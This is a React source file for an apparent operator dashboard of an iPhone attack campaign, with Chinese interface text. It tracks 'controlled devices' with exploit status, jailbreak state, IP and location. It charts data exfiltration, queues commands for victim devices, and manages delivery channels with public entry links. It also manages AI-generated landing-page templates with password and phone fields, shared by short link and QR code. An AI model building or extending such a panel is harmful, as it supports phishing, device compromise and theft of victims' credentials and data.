import React, { useCallback, useEffect, useState } from 'react';
import QRCode from 'qrcode';
import dc from '../dc';
import ChainVersions from './ChainVersions';
import ChainLogs from './ChainLogs';
import WarRecover from './WarRecover';
import {
  Card, SectionTitle, Icon, Skeleton, Empty, Badge, Modal, Drawer,
  Pagination, Tabs, Field, Switch, CopyBtn, useToast, fmtTime, fmtNum, fmtSize,
} from '../components/ui';

const HOST = typeof location !== 'undefined' ? location.hostname : '';
// 设备侧统一入口：走 443 公网 https，不写 IP:7080（设备侧打不开面板端口）
const PUBLIC_ORIGIN = 'https://www.eecport.com';
const ENTRY_URL = PUBLIC_ORIGIN + '/go';
const ENTRY_URL_ALT = 'https://www.eecport.com/go';
const entryUrl = (slug) => `https://www.eecport.com/ch/${slug}`;
const tplUrl = (slug) => `http://${HOST}:7080/t/${slug}`;
const tplChannelUrl = (chSlug, tplSlug) => `http://${HOST}:7080/ch/${chSlug}?tpl=${tplSlug}`;
// 短链：优先用 slug（和模板名绑死，删了重建同 slug 也照旧有效），
// slug 不是纯 ASCII 时才回落到 base36(id + 1024) —— 与投递服务两边口径一致。
// 短链长期有效、不是一次性：模板在，链接就在；生成一次可以一直用。
const SHORT_SAFE = /^[A-Za-z0-9_-]{1,32}$/;
const tplShort = (t) => {
  const slug = String((t && t.slug) || '');
  if (SHORT_SAFE.test(slug)) return slug;
  return (Number((t && t.id) || 0) + 1024).toString(36);
};
const tplShortUrl = (t) => `${PUBLIC_ORIGIN}/s/${encodeURIComponent(tplShort(t))}`;
const tplDlUrl = (t) => `${PUBLIC_ORIGIN}/d/${encodeURIComponent(tplShort(t))}`;
const tplPreviewPath = (id) => `/dc/api/templates/${id}/preview`;

const TONE = {
  active: 'on', online: 'on', success: 'on', done: 'on', completed: 'on', ok: 'on',
  offline: 'off', disabled: 'off', expired: 'off', cancelled: 'off', unknown: 'off',
  pending: 'gold', queued: 'gold', running: 'gold', sent: 'gold',
  failed: 'red', error: 'red', denied: 'red', timeout: 'red',
};
const tone = (v) => TONE[String(v || '').toLowerCase()] || 'off';

function Kpi({ label, value, sub, icon, kind = 'gold', delay = '' }) {
  const tones = {
    gold: 'from-gold/[.14] to-transparent border-gold/20 text-gold',
    red: 'from-seal/[.14] to-transparent border-seal/25 text-seal2',
    green: 'from-emerald-400/[.12] to-transparent border-emerald-400/20 text-emerald-300',
    blue: 'from-sky-400/[.12] to-transparent border-sky-400/20 text-sky-300',
  };
  return (
    <Card className={`anim-up ${delay} p-4 sm:p-5`}>
      <div className="flex items-start justify-between">
        <div className="min-w-0">
          <div className="text-[12px] font-medium tracking-wide text-muted">{label}</div>
          <div className="kpi-num mt-2.5 text-[24px] font-bold leading-none text-txt sm:text-[30px]">{value}</div>
          {sub && <div className="mt-2 truncate text-[11.5px] text-dim">{sub}</div>}
        </div>
        <div className={`grid h-8 w-8 shrink-0 place-items-center rounded-lg border bg-gradient-to-b sm:h-10 sm:w-10 sm:rounded-xl ${tones[kind]}`}>
          <Icon n={icon} className="w-[18px] h-[18px]" />
        </div>
      </div>
    </Card>
  );
}

function ErrCard({ msg, onRetry }) {
  return (
    <Card className="flex items-center justify-between gap-3 p-5 text-[13px] text-seal2">
      <span>加载失败：{msg}</span>
      {onRetry && <button className="btn-ghost btn-xs" onClick={onRetry}>重试</button>}
    </Card>
  );
}

function KV({ items, cols = 'sm:grid-cols-2 xl:grid-cols-3' }) {
  return (
    <div className={`grid grid-cols-1 gap-x-6 gap-y-3 ${cols}`}>
      {items.filter(([, v]) => v !== undefined).map(([k, v]) => (
        <div key={k} className="flex min-w-0 items-baseline gap-2 border-b border-white/[.045] pb-2">
          <span className="w-[86px] shrink-0 text-[11.5px] text-dim">{k}</span>
          <span className="min-w-0 flex-1 break-all text-[12.5px] text-txt/90">{v === null || v === undefined || v === '' ? '—' : v}</span>
        </div>
      ))}
    </div>
  );
}

/* ============================ 总览 ============================ */
function Overview({ onGo }) {
  const [d, setD] = useState(null);
  const [s, setS] = useState(null);
  const [err, setErr] = useState('');
  const [loading, setLoading] = useState(true);
  const [v, setV] = useState(0);

  useEffect(() => {
    let live = true;
    setLoading(true); setErr('');
    Promise.all([dc.stats(), dc.summary()])
      .then(([a, b]) => { if (live) { setD(a); setS(b); } })
      .catch((e) => live && setErr(e.message))
      .finally(() => live && setLoading(false));
    return () => { live = false; };
  }, [v]);

  if (err) return <ErrCard msg={err} onRetry={() => setV((x) => x + 1)} />;
  if (loading || !d) return <div className="grid grid-cols-2 gap-3 sm:gap-4 xl:grid-cols-4">{[0, 1, 2, 3].map((i) => <Card key={i} className="p-5"><Skeleton rows={2} /></Card>)}</div>;

  const trend = d.request_trend || [];
  const dates = d.trend_dates || [];
  const max = Math.max(1, ...trend, ...(d.exfil_trend || []));
  const osList = Object.entries(s?.by_os_version || {}).sort((a, b) => b[1] - a[1]);
  const modelList = Object.entries(s?.by_device_model || {}).sort((a, b) => b[1] - a[1]);

  return (
    <div className="space-y-5">
      <div className="grid grid-cols-2 gap-3 sm:gap-4 xl:grid-cols-4">
        <Kpi label="受控设备" value={fmtNum(d.total_devices)} sub={`在线 ${d.online_devices} · 活跃 ${d.active_devices}`} icon="device" />
        <Kpi label="投递访问" value={fmtNum(d.total_requests)} sub={`今日 ${d.today_requests} 次`} icon="ext" kind="blue" delay="d1" />
        <Kpi label="数据回传" value={fmtNum(d.total_exfil_records || d.total_exfil || 0)} sub={`今日 ${d.today_exfil} 条`} icon="folder" kind="green" delay="d2" />
        <Kpi label="待执行命令" value={fmtNum(d.pending_commands)} sub="队列中等待下发" icon="task" kind="red" delay="d3" />
      </div>

      <div className="grid gap-4 xl:grid-cols-[1.4fr_1fr]">
        <Card className="anim-up d2 overflow-hidden">
          <SectionTitle title="近 7 日投递趋势" sub="按天统计的投递请求与回传量" right={
            <div className="flex items-center gap-3 text-[11px] text-muted">
              <span className="flex items-center gap-1.5"><i className="h-2 w-2 rounded-sm bg-gold/80" />请求</span>
              <span className="flex items-center gap-1.5"><i className="h-2 w-2 rounded-sm bg-seal/70" />回传</span>
            </div>
          } />
          <div className="flex h-[168px] items-end gap-3 px-5 pb-4">
            {dates.map((day, i) => (
              <div key={day} className="flex flex-1 flex-col items-center gap-2">
                <div className="flex h-[128px] w-full items-end justify-center gap-1">
                  <div className="w-1/2 max-w-[16px] rounded-t bg-gradient-to-t from-gold/25 to-gold/80" style={{ height: Math.max(3, (trend[i] || 0) / max * 100) + '%' }} title={`请求 ${trend[i] || 0}`} />
                  <div className="w-1/2 max-w-[16px] rounded-t bg-gradient-to-t from-seal/20 to-seal/70" style={{ height: Math.max(3, ((d.exfil_trend || [])[i] || 0) / max * 100) + '%' }} title={`回传 ${(d.exfil_trend || [])[i] || 0}`} />
                </div>
                <span className="text-[10.5px] text-dim">{day}</span>
              </div>
            ))}
            {!dates.length && <div className="w-full text-center text-[12px] text-dim">暂无趋势数据</div>}
          </div>
        </Card>

        <Card className="anim-up d3 overflow-hidden">
          <SectionTitle title="系统分布" sub="按 iOS 版本与机型" />
          <div className="space-y-3 px-5 pb-5">
            {osList.map(([k, n]) => (
              <div key={k}>
                <div className="mb-1 flex items-center justify-between text-[12px]">
                  <span className="text-txt/85 mono">iOS {k}</span>
                  <span className="text-muted mono">{n}</span>
                </div>
                <div className="h-1.5 overflow-hidden rounded-full bg-white/[.05]">
                  <div className="h-full rounded-full bg-gradient-to-r from-[#f8e3b0] to-[#c99b4c]" style={{ width: Math.max(6, n / Math.max(1, osList[0][1]) * 100) + '%' }} />
                </div>
              </div>
            ))}
            {!osList.length && <div className="py-6 text-center text-[12px] text-dim">暂无设备</div>}
            <div className="mt-4 flex flex-wrap gap-1.5">
              {modelList.map(([k, n]) => <Badge key={k} tone="gold">{k} × {n}</Badge>)}
            </div>
          </div>
        </Card>
      </div>

      <div className="grid gap-4 xl:grid-cols-2">
        <Card className="anim-up d4 overflow-hidden">
          <SectionTitle title="设备健康度" sub="来自 /devices/stats 的实时口径" right={
            <button className="btn-ghost btn-xs" onClick={() => onGo('chain-devices')}>去设备 <Icon n="right" className="w-3 h-3" /></button>
          } />
          <div className="px-5 pb-5">
            <KV items={[
              ['设备总数', s?.devices?.total], ['活跃', s?.devices?.active], ['离线', s?.devices?.offline],
              ['版本分布', osList.map(([k, n]) => `${k}×${n}`).join('  ')],
            ]} />
          </div>
        </Card>
        <Card className="anim-up d5 overflow-hidden">
          <SectionTitle title="最近回传" sub="数据落地明细" right={
            <button className="btn-ghost btn-xs" onClick={() => onGo('chain-exfil')}>全部 <Icon n="right" className="w-3 h-3" /></button>
          } />
          <div className="px-5 pb-5">
            {(s?.recent_exfil || []).length ? (
              <div className="space-y-2">
                {s.recent_exfil.slice(0, 6).map((x, i) => (
                  <div key={i} className="flex items-center justify-between rounded-lg border border-white/[.06] px-3 py-2 text-[12px]">
                    <span className="truncate text-txt/85">{x.category || x.description || '回传'}</span>
                    <span className="ml-3 shrink-0 text-dim mono">{fmtTime(x.uploaded_at || x.created_at)}</span>
                  </div>
                ))}
              </div>
            ) : <Empty text="还没有回传数据" icon="folder" />}
          </div>
        </Card>
      </div>
    </div>
  );
}

/* ============================ 设备 ============================ */
function DeviceDrawer({ uuid, onClose }) {
  const toast = useToast();
  const [dev, setDev] = useState(null);
  const [logs, setLogs] = useState(null);
  const [cmds, setCmds] = useState(null);
  const [tab, setTab] = useState('overview');
  const [note, setNote] = useState('');
  const [groups, setGroups] = useState([]);
  const [busy, setBusy] = useState('');
  const [err, setErr] = useState('');

  const load = useCallback(async () => {
    if (!uuid) return;
    setErr('');
    try { const d = await dc.device(uuid); setDev(d); setNote(d.note || ''); }
    catch (e) { setErr(e.message); }
  }, [uuid]);

  useEffect(() => { load(); }, [load]);
  useEffect(() => { dc.deviceGroups().then((r) => setGroups(r.items || [])).catch(() => {}); }, []);
  useEffect(() => {
    if (tab === 'logs' && !logs) dc.deviceLogs(uuid, { limit: 60 }).then(setLogs).catch((e) => setLogs({ items: [], error: e.message }));
    if (tab === 'commands' && !cmds) dc.commands({ device_uuid: uuid, page: 1, page_size: 40 }).then(setCmds).catch((e) => setCmds({ items: [], error: e.message }));
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [tab, uuid]);

  const patch = async (body, msg) => {
    setBusy('save');
    try { await dc.devicePatch(uuid, body); toast(msg); await load(); }
    catch (e) { toast(e.message, 'err'); } finally { setBusy(''); }
  };

  return (
    <Drawer open={!!uuid} onClose={onClose} title={dev ? (dev.device_model || '设备') + ' · ' + (dev.os_version || '') : '设备详情'} sub={uuid}>
      {err && <div className="m-5 rounded-xl border border-seal/30 bg-seal/10 px-4 py-3 text-[12.5px] text-seal2">{err}</div>}
      {!dev && !err && <div className="p-5"><Skeleton rows={6} /></div>}
      {dev && (
        <>
          <div className="flex flex-wrap items-center gap-2 px-5 pt-4">
            <Badge tone={tone(dev.status)}>{dev.status || 'unknown'}</Badge>
            <Badge tone={tone(dev.exploit_status)}>利用 {dev.exploit_status || '—'}</Badge>
            <Badge tone={dev.enabled ? 'on' : 'off'}>{dev.enabled ? '已启用' : '已停用'}</Badge>
            <span className="ml-auto text-[11px] text-dim">最近心跳 <span className="mono text-muted">{fmtTime(dev.last_seen)}</span></span>
          </div>

          <div className="mt-3">
            <Tabs active={tab} onChange={setTab} tabs={[
              { key: 'overview', label: '概览' },
              { key: 'logs', label: '设备日志', count: logs?.total },
              { key: 'commands', label: '下发命令', count: cmds?.total },
            ]} />
          </div>

          <div className="p-5">
            {tab === 'overview' && (
              <div className="space-y-5">
                <div className="rounded-xl border border-white/[.06] bg-white/[.02] p-4">
                  <KV items={[
                    ['设备标识', dev.device_uuid], ['机型', dev.device_model], ['运行环境', dev.runtime], ['客户端平台', dev.client_platform], ['硬件型号', dev.hw_model],
                    ['iOS 版本', dev.os_version], ['浏览器', dev.browser_name], ['WebKit', dev.webkit_version],
                    ['芯片', dev.chipset], ['越狱', dev.jailbroken], ['IP', dev.ip],
                    ['归属地', dev.ip_location], ['来源域名', dev.host], ['访问路径', dev.access_path],
                    ['渠道 ID', dev.channel_id], ['模板 ID', dev.template_id], ['分组', (groups.find((g) => g.id === dev.group_id) || {}).name],
                    ['首次接入', fmtTime(dev.first_seen)], ['最近心跳', fmtTime(dev.last_seen)], ['最后命令', fmtTime(dev.last_command_time)],
                  ]} />
                </div>

                <div className="grid gap-4 sm:grid-cols-2">
                  <Field label="启用状态" hint="关闭后设备不再接受下发">
                    <div className="flex h-[42px] items-center gap-3">
                      <Switch checked={!!dev.enabled} disabled={busy === 'save'} onChange={(v) => patch({ enabled: v ? 1 : 0 }, v ? '设备已启用' : '设备已停用')} />
                      <span className="text-[12px] text-muted">{dev.enabled ? '当前：启用' : '当前：停用'}</span>
                    </div>
                  </Field>
                  <Field label="设备分组">
                    <select className="field" value={dev.group_id || ''} disabled={busy === 'save'}
                      onChange={(e) => patch({ group_id: e.target.value ? Number(e.target.value) : null }, '分组已更新')}>
                      <option value="">未分组</option>
                      {groups.map((g) => <option key={g.id} value={g.id}>{g.name}（{g.device_count}）</option>)}
                    </select>
                  </Field>
                </div>

                <Field label="备注">
                  <div className="flex gap-2">
                    <input className="field" value={note} onChange={(e) => setNote(e.target.value)} placeholder="给这台设备加个标记" />
                    <button className="btn-gold btn-xs !px-3" disabled={busy === 'save'} onClick={() => patch({ note }, '备注已保存')}>保存</button>
                  </div>
                </Field>
              </div>
            )}

            {tab === 'logs' && (
              <div className="space-y-2">
                {!logs && <Skeleton rows={6} />}
                {logs?.error && <div className="text-[12.5px] text-seal2">{logs.error}</div>}
                {logs?.items?.length ? logs.items.map((l, i) => (
                  <div key={i} className="rounded-xl border border-white/[.06] bg-white/[.02] px-3.5 py-2.5">
                    <div className="flex items-center gap-2">
                      <Badge tone={l.level === 'error' ? 'red' : l.level === 'warn' ? 'gold' : 'off'}>{l.type || 'log'}</Badge>
                      <span className="min-w-0 flex-1 truncate text-[12.5px] text-txt/90">{l.title}</span>
                      <span className="shrink-0 text-[11px] text-dim mono">{fmtTime(l.time)}</span>
                    </div>
                    {l.detail && <div className="mt-1.5 break-all text-[11.5px] leading-relaxed text-dim">{l.detail}</div>}
                  </div>
                )) : (!logs || logs.items ? <Empty text="暂无日志" icon="log" /> : null)}
              </div>
            )}

            {tab === 'commands' && (
              <div className="space-y-2">
                {!cmds && <Skeleton rows={5} />}
                {cmds?.items?.length ? cmds.items.map((c) => (
                  <div key={c.id} className="flex items-center gap-3 rounded-xl border border-white/[.06] bg-white/[.02] px-3.5 py-2.5">
                    <span className="mono shrink-0 text-[11px] text-dim">#{c.id}</span>
                    <span className="mono min-w-0 flex-1 truncate text-[12px] text-txt/85">{c.command}</span>
                    <Badge tone={tone(c.status)}>{c.status}</Badge>
                  </div>
                )) : (!cmds || cmds.items ? <Empty text="该设备暂无下发记录" icon="task" /> : null)}
              </div>
            )}
          </div>
        </>
      )}
    </Drawer>
  );
}

function DevicesTab() {
  const [q, setQ] = useState({ page: 1, page_size: 20, search: '', status: '' });
  const [data, setData] = useState(null);
  const [loading, setLoading] = useState(true);
  const [err, setErr] = useState('');
  const [uuid, setUuid] = useState('');
  const [stats, setStats] = useState(null);

  const load = useCallback(async () => {
    setLoading(true); setErr('');
    try {
      const [r, st] = await Promise.all([
        dc.devices({ skip: (q.page - 1) * q.page_size, limit: q.page_size, search: q.search, status: q.status }),
        dc.devices({ skip: 0, limit: 1 }).then(() => null).catch(() => null),
      ]);
      setData(r);
      if (st) setStats(st);
    } catch (e) { setErr(e.message); } finally { setLoading(false); }
  }, [q]);
  useEffect(() => { load(); }, [load]);

  const rows = data?.items || [];
  return (
    <div className="space-y-4">
      <Card className="p-4">
        <div className="flex flex-wrap items-center gap-2">
          <div className="relative min-w-[200px] flex-1">
            <Icon n="search" className="pointer-events-none absolute left-3 top-1/2 w-4 h-4 -translate-y-1/2 text-dim" />
            <input className="field !pl-9" placeholder="搜索 UUID / IP / 机型 / 版本 / 备注"
              value={q.search} onChange={(e) => setQ({ ...q, page: 1, search: e.target.value })} />
          </div>
          <select className="field !w-auto" value={q.status} onChange={(e) => setQ({ ...q, page: 1, status: e.target.value })}>
            <option value="">全部状态</option>
            <option value="active">active</option>
            <option value="offline">offline</option>
          </select>
          <button className="btn-ghost" onClick={load}><Icon n="refresh" className="w-3.5 h-3.5" />刷新</button>
          <span className="ml-auto text-[12px] text-muted">共 <span className="mono text-txt">{data?.total ?? 0}</span> 台</span>
        </div>
      </Card>

      {err ? <ErrCard msg={err} onRetry={load} /> : (
        <Card className="overflow-hidden">
          {loading ? <Skeleton rows={8} /> : (
            <div className="overflow-x-auto">
              <table className="w-full min-w-[860px]">
                <thead><tr className="border-b border-white/[.06]">
                  <th className="th">设备</th><th className="th">系统</th><th className="th">网络</th>
                  <th className="th">状态</th><th className="th">利用</th><th className="th">渠道</th>
                  <th className="th">最近心跳</th><th className="th"></th>
                </tr></thead>
                <tbody>
                  {rows.map((d) => (
                    <tr key={d.device_uuid} className="rowline cursor-pointer transition hover:bg-white/[.025]" onClick={() => setUuid(d.device_uuid)}>
                      <td className="td">
                        <div className="flex items-center gap-2.5">
                          <span className="grid h-7 w-7 place-items-center rounded-lg border border-gold/25 bg-gold/10 text-[11px] text-gold"><Icon n="device" className="h-3.5 w-3.5" /></span>
                          <div className="leading-tight">
                            <div className="text-[12.5px] text-txt">{d.device_model || 'iPhone'}</div>
                            <div className="mono mt-0.5 text-[10.5px] text-dim">{String(d.device_uuid).slice(0, 14)}…</div>
                          </div>
                        </div>
                      </td>
                      <td className="td"><span className="mono">{d.os_version || '—'}</span><span className="ml-2 text-[11px] text-dim">{d.browser_name || ''}</span></td>
                      <td className="td"><span className="mono">{d.ip || '—'}</span><div className="text-[11px] text-dim">{d.ip_location || '—'}</div></td>
                      <td className="td"><Badge tone={tone(d.status)}>{d.status || '—'}</Badge></td>
                      <td className="td"><Badge tone={tone(d.exploit_status)}>{d.exploit_status || '—'}</Badge></td>
                      <td className="td mono text-[12px]">{d.channel_id || '—'}</td>
                      <td className="td text-[12px] text-muted">{fmtTime(d.last_seen)}</td>
                      <td className="td text-right"><button className="btn-ghost btn-xs">详情</button></td>
                    </tr>
                  ))}
                </tbody>
              </table>
              {!rows.length && <Empty text="没有符合条件的设备" icon="device" />}
            </div>
          )}
          {data && data.total > q.page_size && (
            <Pagination page={q.page} size={q.page_size} total={data.total}
              onChange={(p) => setQ({ ...q, page: p })} onSize={(s) => setQ({ ...q, page: 1, page_size: s })} />
          )}
        </Card>
      )}

      <DeviceDrawer uuid={uuid} onClose={() => { setUuid(''); load(); }} />
    </div>
  );
}

/* ============================ 渠道 ============================ */
const emptyChannel = { slug: '', name: '', color: '#e6bd6b', domain_whitelist: '', note: '', enabled: true, default_template_id: null };

function ChannelsTab() {
  const toast = useToast();
  const [data, setData] = useState(null);
  const [tpls, setTpls] = useState([]);
  const [loading, setLoading] = useState(true);
  const [err, setErr] = useState('');
  const [form, setForm] = useState(null);
  const [busy, setBusy] = useState(false);
  const [confirmDel, setConfirmDel] = useState(null);

  const load = useCallback(async () => {
    setLoading(true); setErr('');
    try {
      const [ch, tp] = await Promise.all([dc.channels(), dc.templates().catch(() => ({ items: [] }))]);
      setData(ch);
      setTpls(tp?.items || []);
    } catch (e) { setErr(e.message); } finally { setLoading(false); }
  }, []);
  useEffect(() => { load(); }, [load]);

  const save = async () => {
    setBusy(true);
    try {
      const body = {
        slug: form.slug.trim(), name: form.name.trim(), color: form.color || '#e6bd6b',
        domain_whitelist: form.domain_whitelist || null, note: form.note || null, enabled: !!form.enabled,
        default_template_id: form.default_template_id ? Number(form.default_template_id) : null,
      };
      if (form.id) await dc.channelUpdate(form.id, body);
      else await dc.channelCreate(body);
      toast(form.id ? '渠道已更新' : '渠道已创建');
      setForm(null); await load();
    } catch (e) { toast(e.message, 'err'); } finally { setBusy(false); }
  };

  const rows = data?.items || [];
  return (
    <div className="space-y-4">
      <Card className="p-4">
        <div className="flex flex-wrap items-center gap-2">
          <div className="text-[12.5px] text-muted">渠道决定投递入口：<span className="mono text-gold">/ch/&lt;slug&gt;</span>，每台进入的设备都会记到对应渠道下。</div>
          <div className="flex w-full items-center gap-2 rounded-lg border border-white/[.07] bg-white/[.02] px-3 py-2 sm:w-auto">
            <span className="shrink-0 text-[11.5px] text-dim">设备侧填</span>
            <span className="mono truncate text-[12px] text-gold">{ENTRY_URL}</span>
            <CopyBtn text={ENTRY_URL} />
          </div>
          <div className="ml-auto flex gap-2">
            <button className="btn-ghost" onClick={load}><Icon n="refresh" className="w-3.5 h-3.5" />刷新</button>
            <button className="btn-gold" onClick={() => setForm({ ...emptyChannel })}><Icon n="plus" className="w-3.5 h-3.5" />新建渠道</button>
          </div>
        </div>
      </Card>

      {err ? <ErrCard msg={err} onRetry={load} /> : (
        <Card className="overflow-hidden">
          {loading ? <Skeleton rows={5} /> : (
            <div className="overflow-x-auto">
              <table className="w-full min-w-[1040px]">
                <thead><tr className="border-b border-white/[.06]">
                  <th className="th">渠道</th><th className="th">投递入口</th><th className="th">默认落地模板</th><th className="th">API Key</th>
                  <th className="th">访问</th><th className="th">设备</th><th className="th">状态</th><th className="th"></th>
                </tr></thead>
                <tbody>
                  {rows.map((c) => (
                    <tr key={c.id} className="rowline">
                      <td className="td">
                        <div className="flex items-center gap-2">
                          <span className="h-2.5 w-2.5 rounded-sm" style={{ background: c.color || '#e6bd6b' }} />
                          <div className="leading-tight">
                            <div className="text-[12.5px] text-txt">{c.name}</div>
                            <div className="mono mt-0.5 text-[10.5px] text-dim">#{c.id} · {c.slug}</div>
                          </div>
                        </div>
                      </td>
                      <td className="td">
                        <div className="flex items-center gap-1.5">
                          <span className="mono text-[11.5px] text-muted">{entryUrl(c.slug)}</span>
                          <CopyBtn text={entryUrl(c.slug)} />
                        </div>
                      </td>
                      <td className="td">
                        {c.default_template_id
                          ? <span className="text-[12px] text-gold">{(c.template_name || (tpls.find((t) => t.id === c.default_template_id) || {}).name || '#' + c.default_template_id)}</span>
                          : <span className="text-[11px] text-dim">默认投递页</span>}
                      </td>
                      <td className="td"><div className="flex items-center gap-1.5"><span className="mono text-[11px] text-dim">{String(c.api_key || '').slice(0, 10)}…</span><CopyBtn text={c.api_key || ''} /></div></td>
                      <td className="td mono">{fmtNum(c.visit_count)}</td>
                      <td className="td mono">{fmtNum(c.device_count)}</td>
                      <td className="td"><Badge tone={c.enabled ? 'on' : 'off'}>{c.enabled ? '启用' : '停用'}</Badge></td>
                      <td className="td">
                        <div className="flex justify-end gap-1.5">
                          <button className="btn-ghost btn-xs" onClick={() => setForm({ ...c, domain_whitelist: c.domain_whitelist || '', note: c.note || '' })}>编辑</button>
                          <button className="btn-ghost btn-xs" onClick={async () => {
                            try { const r = await dc.channelRotate(c.id); toast('新 Key：' + String(r.api_key || '').slice(0, 12) + '…'); await load(); }
                            catch (e) { toast(e.message, 'err'); }
                          }}>换 Key</button>
                          <button className="btn-danger btn-xs" onClick={() => setConfirmDel(c)}>删除</button>
                        </div>
                      </td>
                    </tr>
                  ))}
                </tbody>
              </table>
              {!rows.length && <Empty text="还没有渠道" icon="layers" />}
            </div>
          )}
        </Card>
      )}

      <Modal open={!!form} onClose={() => setForm(null)} title={form?.id ? '编辑渠道' : '新建渠道'}
        footer={<><button className="btn-ghost" onClick={() => setForm(null)}>取消</button>
          <button className="btn-gold" disabled={busy || !form?.slug || !form?.name} onClick={save}>{busy ? '保存中…' : '保存'}</button></>}>
        {form && (
          <div className="space-y-4">
            <Field label="渠道名称" hint="给人看的名字，例如「来财 01」">
              <input className="field" value={form.name} onChange={(e) => setForm({ ...form, name: e.target.value })} />
            </Field>
            <Field label="Slug（入口标识）" hint={`投递入口将是 ${HOST}:7080/ch/${form.slug || '<slug>'}`}>
              <input className="field mono" value={form.slug} onChange={(e) => setForm({ ...form, slug: e.target.value.replace(/[^a-zA-Z0-9_-]/g, '') })} />
            </Field>
            <div className="grid gap-4 sm:grid-cols-2">
              <Field label="标记色">
                <input className="field mono" value={form.color} onChange={(e) => setForm({ ...form, color: e.target.value })} />
              </Field>
              <Field label="启用">
                <div className="flex h-[42px] items-center gap-3">
                  <Switch checked={!!form.enabled} onChange={(v) => setForm({ ...form, enabled: v })} />
                  <span className="text-[12px] text-muted">{form.enabled ? '启用中' : '已停用'}</span>
                </div>
              </Field>
            </div>
            <Field label="默认落地模板" hint="从该渠道进来的设备归属这个模板，访问与回传按它归档；留空 = 内置默认投递页">
              <select className="field" value={form.default_template_id || ''}
                onChange={(e) => setForm({ ...form, default_template_id: e.target.value ? Number(e.target.value) : null })}>
                <option value="">内置默认投递页</option>
                {tpls.map((t) => <option key={t.id} value={t.id}>{t.name} · /t/{t.slug}</option>)}
              </select>
            </Field>
            <Field label="域名白名单" hint="留空表示不限制；多个用逗号分隔">
              <input className="field" value={form.domain_whitelist || ''} onChange={(e) => setForm({ ...form, domain_whitelist: e.target.value })} />
            </Field>
            <Field label="备注">
              <textarea className="field h-20 resize-none" value={form.note || ''} onChange={(e) => setForm({ ...form, note: e.target.value })} />
            </Field>
          </div>
        )}
      </Modal>

      <Modal open={!!confirmDel} onClose={() => setConfirmDel(null)} title="删除渠道"
        footer={<><button className="btn-ghost" onClick={() => setConfirmDel(null)}>取消</button>
          <button className="btn-danger" onClick={async () => {
            try { await dc.channelDelete(confirmDel.id); toast('渠道已删除'); setConfirmDel(null); await load(); }
            catch (e) { toast(e.message, 'err'); }
          }}>确认删除</button></>}>
        <p className="text-[13px] text-muted">删除渠道 <span className="text-gold">{confirmDel?.name}</span> 后，该入口 <span className="mono">/ch/{confirmDel?.slug}</span> 立即失效，已进入设备不受影响。</p>
      </Modal>
    </div>
  );
}

/* ============================ 模板 ============================ */
const emptyTpl = {
  slug: '', name: '', category: 'generic', title: '', subtitle: '', cta: '',
  description: '', preview_url: '', enabled: true,
  html_index: '', html_frame: '', js_assets: '', css_assets: '',
  fields: [], features: [],
};

const FIELD_TYPES = [
  ['text', '文本'], ['password', '密码'], ['tel', '电话/数字'],
  ['email', '邮箱'], ['textarea', '多行文本'], ['number', '数字'],
];

function Chip({ children, onRemove }) {
  return (
    <span className="inline-flex items-center gap-1.5 rounded-lg border border-white/10 bg-white/[.04] px-2.5 py-1 text-[11.5px] text-txt/85">
      {children}
      <button type="button" className="text-dim transition hover:text-seal2" onClick={onRemove}>✕</button>
    </span>
  );
}

function TemplatesTab() {
  const toast = useToast();
  const [data, setData] = useState(null);
  const [loading, setLoading] = useState(true);
  const [err, setErr] = useState('');
  const [form, setForm] = useState(null);
  const [busy, setBusy] = useState(false);
  const [aiBusy, setAiBusy] = useState(false);
  const [aiHint, setAiHint] = useState('');
  const [aiInfo, setAiInfo] = useState(null);
  const [showHtml, setShowHtml] = useState(false);
  const [newFeat, setNewFeat] = useState('');
  const [share, setShare] = useState(null);
  const [shareChs, setShareChs] = useState([]);
  const [qrImg, setQrImg] = useState('');

  const openShare = async (t) => {
    setShare(t); setShareChs([]); setQrImg('');
    try { const c = await dc.channels(); setShareChs(c?.items || []); } catch { setShareChs([]); }
  };

  useEffect(() => {
    if (!share) { setQrImg(''); return; }
    let alive = true;
    QRCode.toDataURL(tplShortUrl(share), {
      margin: 1, width: 360, errorCorrectionLevel: 'M',
      color: { dark: '#0d1626', light: '#ffffff' },
    }).then((d) => { if (alive) setQrImg(d); }).catch(() => { if (alive) setQrImg(''); });
    return () => { alive = false; };
  }, [share]);

  const downloadHtml = (t) => {
    const html = t.html_index || t.html_frame || `<!doctype html><html><head><meta charset="utf-8"><title>${t.name || t.slug}</title></head><body style="font-family:-apple-system,sans-serif;padding:40px"><h1>${t.name || t.slug}</h1></body></html>`;
    const blob = new Blob([html], { type: 'text/html;charset=utf-8' });
    const a = document.createElement('a');
    const u = URL.createObjectURL(blob);
    a.href = u; a.download = (t.slug || 'template') + '.html';
    document.body.appendChild(a); a.click(); a.remove();
    setTimeout(() => URL.revokeObjectURL(u), 2000);
    toast('已下载 ' + (t.slug || 'template') + '.html');
  };

  const load = useCallback(async () => {
    setLoading(true); setErr('');
    try { setData(await dc.templates()); } catch (e) { setErr(e.message); } finally { setLoading(false); }
  }, []);
  useEffect(() => { load(); }, [load]);

  const openNew = () => {
    setForm({ ...emptyTpl, fields: [], features: [] });
    setAiHint(''); setAiInfo(null); setShowHtml(false); setNewFeat('');
  };

  const openEdit = (t) => {
    setForm({
      ...emptyTpl, ...t,
      description: t.description || '', preview_url: t.preview_url || '',
      subtitle: t.subtitle || '', cta: t.cta || '',
      fields: Array.isArray(t.fields) ? t.fields : [],
      features: Array.isArray(t.features) ? t.features : [],
      html_index: t.html_index || '', html_frame: t.html_frame || '',
      js_assets: t.js_assets || '', css_assets: t.css_assets || '',
    });
    setAiHint(''); setNewFeat(''); setShowHtml(false);
    setAiInfo(t.html_index ? { reason: '该模板已有页面内容，可直接改写，或重新匹配生成一版' } : null);
  };

  const runAI = async (regen) => {
    if (!form?.name?.trim()) return toast('先填写模板名称', 'err');
    setAiBusy(true);
    try {
      const payload = { name: form.name.trim(), hint: (aiHint || '').trim() };
      if (regen) {
        payload.fields = form.fields;
        payload.features = form.features;
        payload.title = form.title;
        payload.subtitle = form.subtitle;
        payload.cta = form.cta;
        payload.slug = form.slug;
      }
      const r = await dc.templatePlan(payload);
      setForm((f) => ({
        ...f,
        slug: r.slug || f.slug,
        category: r.category || f.category,
        title: r.title || f.title,
        subtitle: r.subtitle || f.subtitle,
        cta: r.cta || f.cta,
        description: f.description || r.description,
        fields: r.fields || [],
        features: r.features || [],
        html_index: r.html_index || '',
      }));
      setAiInfo({ reason: r.reason, scene: r.scene_label, accent: r.accent });
      toast(regen ? '页面已按当前资料项重新生成' : '已自动匹配资料与功能');
